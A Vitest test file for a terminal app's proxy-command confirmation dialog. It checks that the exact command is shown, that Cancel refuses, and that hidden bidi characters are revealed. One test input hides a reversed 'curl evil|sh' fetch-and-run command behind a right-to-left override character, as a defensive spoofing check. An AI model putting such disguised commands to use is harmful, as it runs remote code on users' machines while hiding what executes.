// @vitest-environment happy-dom
import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, describe, expect, it, vi } from "vitest";

vi.mock("@tauri-apps/api/core", () => ({ invoke: vi.fn() }));
vi.mock("@tauri-apps/api/event", () => ({
  listen: vi.fn(async () => () => {}),
}));

import { useProxyCommandAsks } from "@/lib/terminal/proxyCommand";
import ProxyCommandDialog from "./ProxyCommandDialog";

(
  globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }
).IS_REACT_ACT_ENVIRONMENT = true;

let root: Root | undefined;
afterEach(async () => {
  if (root) await act(async () => root?.unmount());
  document.body.innerHTML = "";
});

const button = (label: string) =>
  [...document.querySelectorAll("button")].find(
    (b) => b.textContent?.trim() === label,
  );

describe("ProxyCommandDialog", () => {
  it("shows the exact command and answers", async () => {
    const resolve = vi.fn();
    useProxyCommandAsks.setState({
      queue: [
        {
          host: "db",
          proxy: "cloudflared",
          command: "cloudflared access ssh --hostname %h",
          resolve,
        },
      ],
    });
    root = createRoot(document.body.appendChild(document.createElement("div")));
    await act(async () => root?.render(<ProxyCommandDialog />));
    const text = document.body.textContent ?? "";
    expect(text).toContain("Run a proxy command?");
    expect(text).toContain(
      'Connecting to db runs this command on this device (proxy "cloudflared"):',
    );
    expect(document.querySelector("pre")?.textContent).toBe(
      "cloudflared access ssh --hostname %h",
    );
    await act(async () => button("Run and connect")?.click());
    expect(resolve).toHaveBeenCalledWith(true);
    expect(useProxyCommandAsks.getState().queue).toHaveLength(0);
  });

  it("Cancel refuses", async () => {
    const resolve = vi.fn();
    useProxyCommandAsks.setState({
      queue: [{ host: "db", proxy: "p", command: "x", resolve }],
    });
    root = createRoot(document.body.appendChild(document.createElement("div")));
    await act(async () => root?.render(<ProxyCommandDialog />));
    await act(async () => button("Cancel")?.click());
    expect(resolve).toHaveBeenCalledWith(false);
  });

  it("makes hidden and direction-changing characters visible", async () => {
    useProxyCommandAsks.setState({
      queue: [
        {
          host: "db",
          proxy: "p",
          command: "nc %h %p\u202e;hs|live lruc\u200b",
          resolve: vi.fn(),
        },
      ],
    });
    root = createRoot(document.body.appendChild(document.createElement("div")));
    await act(async () => root?.render(<ProxyCommandDialog />));
    expect(document.querySelector("pre")?.textContent).toBe(
      "nc %h %p<U+202E>;hs|live lruc<U+200B>",
    );
  });
});
